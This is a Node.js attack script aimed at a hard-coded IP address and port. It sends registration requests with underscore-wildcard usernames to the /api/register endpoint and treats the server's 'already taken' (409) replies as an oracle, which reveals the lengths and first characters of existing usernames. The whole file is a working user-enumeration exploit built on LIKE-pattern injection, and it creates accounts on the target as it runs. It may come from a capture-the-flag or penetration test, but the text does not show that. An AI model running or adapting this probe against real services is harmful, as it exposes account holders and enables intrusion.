import http from 'node:http';

const HOST = '110.42.47.164';

function call(port, path, { method = 'GET', body = null, cookie = null, headers = {} } = {}) {
  return new Promise((resolve) => {
    const h = { ...headers };
    if (body) { h['Content-Type'] = 'application/json'; h['Content-Length'] = Buffer.byteLength(body); }
    if (cookie) h['Cookie'] = cookie;
    const r = http.request({ host: HOST, port, path, method, headers: h, timeout: 6000 }, (res) => {
      let d = '';
      res.setEncoding('utf8');
      res.on('data', (c) => (d += c));
      res.on('end', () => resolve({ status: res.statusCode, text: d, headers: res.headers }));
    });
    r.on('timeout', () => { r.destroy(); resolve({ status: 'to', text: '' }); });
    r.on('error', (e) => resolve({ status: 'err' + e.code, text: '' }));
    if (body) r.write(body);
    r.end();
  });
}

const P = 32074;
const reg = (n, p = 'q1') => call(P, '/api/register', { method: 'POST', body: JSON.stringify({ username: n, password: p }) });

console.log('=== 1. underscore wildcard oracle (LIKE?) ===');
for (const n of ['___', '____', '_____', '______', '________', '____________', '____________________']) {
  const r = await reg(n);
  console.log('  ' + JSON.stringify(n).padEnd(26), 'len=' + n.length, r.status, r.text.slice(0, 50));
}

console.log('\n=== 2. all-underscore of every length 3..20 (fresh checks) ===');
for (let L = 3; L <= 20; L++) {
  const n = '_'.repeat(L);
  const r = await reg(n);
  if (r.status !== 200) console.log('  len', L, '->', r.status, r.text.slice(0, 40));
}

console.log('\n=== 3. if any underscore hit, expand rows (indices) ===');
const hits = [];
for (let L = 3; L <= 20; L++) {
  const n = '_'.repeat(L);
  const r = await call(P, '/api/register', { method: 'POST', body: JSON.stringify({ username: n, password: 'q1' }) });
  if (r.status === 409) hits.push(L);
}
console.log('  lengths already-taken by SOME user:', hits.join(',') || '(none)');

console.log('\n=== 4. mixed pattern probes (5-char, first char fixed) ===');
const firsts = 'abcdefghijklmnopqrstuvwxyz0123456789_';
const found = [];
for (const c of firsts) {
  const n = c + '____';
  const r = await call(P, '/api/register', { method: 'POST', body: JSON.stringify({ username: n, password: 'q1' }) });
  if (r.status === 409) found.push(c);
}
console.log('  5-char names starting with:', found.join('') || '(none)');
